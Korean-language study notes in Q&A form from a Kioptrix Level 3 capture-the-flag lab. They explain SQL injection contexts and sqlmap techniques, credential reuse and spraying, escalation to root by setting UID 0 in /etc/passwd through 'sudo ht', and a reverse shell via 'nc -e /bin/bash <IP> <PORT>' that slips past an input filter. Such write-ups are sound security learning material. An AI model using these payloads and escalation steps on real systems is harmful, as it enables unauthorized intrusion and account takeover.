# Kioptrix Level 3 — 개념 정리 Q&A


이 머신을 풀면서 실제로 떠올랐던 개념 질문들을 정리.

---

## Q1. root가 목표인데 왜 일반 사용자 계정을 봐야 하나?

권한상승은 보통 한 방이 아니라 **계단식**: `서비스계정(www-data) → 사람 계정 → root`.

- **계정마다 권한(열쇠고리)이 다름.** `www-data`는 웹서버용으로 권한을 깎아둔 계정이라 sudo 권한도, 쓸 만한 그룹 소속도 거의 없다. **`sudo` 규칙은 사용자별로 지정**되므로, 특정 권한을 가진 사람 계정으로 먼저 건너가야 root 사다리에 올라탈 수 있다. (이 박스: loneferret만 `sudo ht` 가능)
- **저권한 서비스 쉘은 불구 쉘.** TTY도 없어 인터랙티브 작업(ht 같은 에디터)이 안 된다. 정상 로그인 세션이 필요.
- **자격증명 재사용/연쇄.** 웹앱 DB의 비번이 OS 계정 비번으로 재사용되는 경우가 흔하다.

> 요약: **SUID/sudo = root로 가는 마지막 점프대, 사람 계정 = 그 점프대에 올라설 발판.**

---

## Q2. DB에서 나온 계정이 시스템 계정과 같은지 어떻게 아나?

**모른다 — 가설이고, 테스트로 검증한다.**

의심 근거(단정 아님):
1. 테이블명이 `dev_accounts` (사이트 가입자 테이블 `gallarific_users`와 별개 → "개발자/관리자" 뉘앙스)
2. **결정적:** username(`dreg`, `loneferret`)이 `/etc/passwd`의 사람 계정과 **정확히 일치**

검증 = **그냥 로그인 시도**. 되면 가설 확정, 안 되면 웹 전용이었던 것.

> 실무 방법론 = **credential spraying / reuse 가정**: 자격증명을 어디서 하나 주우면 가진 모든 인증 지점(SSH, su, 다른 서비스)에 다 뿌려본다. "모르니까 싸고 되돌릴 수 있는 테스트로 검증."

---

## Q3. 정렬(sort) 파라미터 SQLi vs id(WHERE) 파라미터 SQLi 차이?

- **ORDER BY 컨텍스트(sort)**: 입력이 `ORDER BY <여기>`에 들어감. `' OR 1=1--` 같은 **고전 WHERE payload가 안 먹는다**(문법 안 맞음). 정렬 변화나 블라인드로 판단해야 함.
- **WHERE 컨텍스트(id)**: `WHERE id=<여기>`. **UNION 기반 직접 추출이 바로 됨** → 훨씬 쉽다.

이 박스는 `sort`가 의심됐지만 실제론 `id`(WHERE)가 취약 → UNION으로 깔끔하게 덤프.

> 교훈: 눈에 띄는 파라미터만 보지 말고 **전부 테스트**.

---

## Q4. sqlmap이 찾은 4가지 기법(boolean/error/time/UNION)은 각각 뭔가?

| 기법 | 원리 | 쓰임 |
|---|---|---|
| **Boolean-based blind** | 참/거짓 조건 주입 → **페이지 차이**로 추론 | 출력/에러가 안 보일 때 |
| **Error-based (FLOOR 등)** | DB를 강제로 에러내서 **에러 메시지에 데이터를 실어** 유출 | 에러가 화면에 뜰 때 |
| **Time-based blind** | "참이면 `SLEEP(5)`" → **응답 지연 시간**으로 판단 | 출력도 에러도 차이 없을 때(가장 느림) |
| **UNION-based** | `UNION SELECT`로 데이터를 페이지에 **직접** 끌어옴 | 컬럼 수/가시 컬럼 알면 가장 빠름 |

- 이 박스: UNION 6컬럼. sqlmap payload를 뜯어보면 수동 UNION과 **구조가 동일**:
  `UNION ALL SELECT NULL,CONCAT(0x..,데이터,0x..),NULL,NULL,NULL,NULL-- -`
  (6개 NULL = 6컬럼, 2번째 = 가시 컬럼, hex = sqlmap 출력 마커, `-- -` = 꼬리 `order by` 주석처리)

---

## Q5. 실무에서 sqlmap 많이 쓰나? 우리가 못 쓰는 건?

- **많이 쓴다** — SQLi 확인 후 덤프 노가다를 대신해준다.
- 단, **아무렇게나 `--batch`로 안 돌림** — stacked query/공격적 기법이 운영 DB를 건드릴 수 있어 `--risk`/`--level` 조절.
- **못/안 쓰는 경우:** ① 고객사가 RoE로 자동화 툴 금지, ② 일부 버그바운티가 자동 스캐너 금지, ③ 운영 환경이라 조심, ④ CTF/학습은 수동 권장.
- **수동이 기본기인 이유:** sqlmap이 항상 되는 게 아님(특이 컨텍스트, WAF 우회, tamper 튜닝, 오탐 판별). 수동으로 원리를 알아야 sqlmap도 제대로 몰고, 안 될 때 손으로 뚫는다.

> 베스트 프랙티스: **수동으로 찾고 이해 → 확인되면 sqlmap으로 덤프 가속.**

---

## Q6. root 경로가 아니었던 RCE도 보고서에 넣어야 하나?

**넣는다 — 단, "root로 가는 길"이 아니라 독립 취약점으로.**

1. **LotusCMS 인증없는 RCE는 그 자체로 Critical.** root로 이어지든 아니든 심각도 최상. 실무 보고서는 발견한 **모든 취약점을 심각도별로** 기록(CTF의 "최단경로"와 다름).
2. **사실 이것도 root로 갈 수 있는 경로.** www-data 쉘에서 갤러리 설정 파일을 읽으면 DB 접속정보가 평문 → 로컬 mysql → `dev_accounts` → loneferret → root. 즉 **RCE·SQLi 둘 다 "같은 자격증명 노출"로 수렴**.
3. **독립 침투 벡터 2개 = 공격 표면이 넓다는 증거** → 보고서가 더 강해짐.

> 구성: `[Finding 1] RCE` / `[Finding 2] SQLi` 를 각각 쓰고, `[Chain]`에서 creds→root 연결, `[Note]`로 두 벡터 수렴 언급.

---

## Q7. 왜 Metasploit 안 쓰고 수동으로 했나?

- MSF 모듈(`lcms_php_exec`)은 **세션이 안 생성**됨(페이로드 스테이징 실패).
- exploit-db의 `16982.txt`는 **실행형 스크립트가 아니라 텍스트 어드바이저리** → 공격 기법을 읽고 직접 재현해야 함.
- 거기에 인코딩 함정(`#` fragment, `&` 필터)까지 겹쳐 수동으로 조립하게 됨.

> "자동화 도구가 안 먹혀 수동으로 내려간" 전형. 오히려 취약점 원리를 투명하게 이해하게 됨.

---

## Q8. /etc/passwd UID를 0으로 바꾸면 왜 root가 되나? su는 왜 안 됐나?

- **UID 0 = root 권한.** `/etc/passwd`의 3번째 필드(UID)를 0으로 바꾸면 그 계정이 root 권한을 갖는다.
- 단, **이미 인증된 현재 세션은 uid 그대로.** 변경은 **새 인증 세션**에서 반영된다.
- `su loneferret`는 PAM 설정에 따라 까다로울 수 있음. **SSH 재로그인**이 가장 확실(그 시점에 passwd를 새로 읽어 uid 0 부여).

---

## Q9. /etc/passwd를 cat/vi로 볼 순 있는데 왜 수정이 안 됐나?

- `/etc/passwd`는 **root 소유 + root만 쓰기 가능**.
- loneferret 권한으로는 **읽기(read)만** 되고 저장(write)이 안 됨(read-only). → `vi`로 고쳐도 저장 실패.
- **`sudo ht`는 root 권한으로 실행**되므로 쓰기가 됨. (sudoers가 `ht`만 허용, `su`는 `!`로 금지했기 때문에 ht가 유일한 통로)

---

## Q10. ht F-key가 글자로 찍힌 이유 / SSH 레거시 알고리즘 에러?

- **ht F-key 문제:** www-data **nc 쉘(no-TTY)**에서 ht를 돌려 기능키/시그널이 깨짐. (Ctrl+C/Z에 쉘이 통째로 끊기는 게 TTY 없음의 증거.) → **칼리에서 직접 SSH(정상 PTY)**로 해결.
- **SSH `no matching host key type`:** 최신 OpenSSH가 구형 `ssh-rsa`/`ssh-dss`, 구형 Kex를 보안상 **기본 비활성화**. 구형 서버와 협상하려면 명시적으로 재활성화:
  ```bash
  ssh -oHostKeyAlgorithms=+ssh-rsa -oKexAlgorithms=+diffie-hellman-group1-sha1 user@host
  # 필요시 -oCiphers=+aes128-cbc 추가
  ```

---

## Q11. 왜 reverse shell이 자꾸 실패했나? (입력 필터 추정)

- `page` 파라미터에 **`&`/`>&`/`|`/`2>&1` 등 셸 메타문자**가 들어가면 parse error도 없이 **기본 index 페이지로 폴백**(인젝션 무력화). → 입력 필터/검증 정황.
- 반면 **공백·`;`는 통과**(`ls -l /bin/nc`, `id;id` 정상).
- 정확히 어떤 문자가 걸리는지는 특정 못 했고 `&`/`|`/`>`가 유력.
- **우회:** 위험 문자를 안 쓰는 `nc -e /bin/bash <IP> <PORT>` (bash `/dev/tcp`도 이 박스에선 불안정했음).

> 교훈: payload가 조용히 실패(에러 없이 정상 페이지)하면 **입력 필터/검증**을 의심하고, **문자 단위로 통과 여부를 테스트**해 안전 문자 조합을 찾는다.
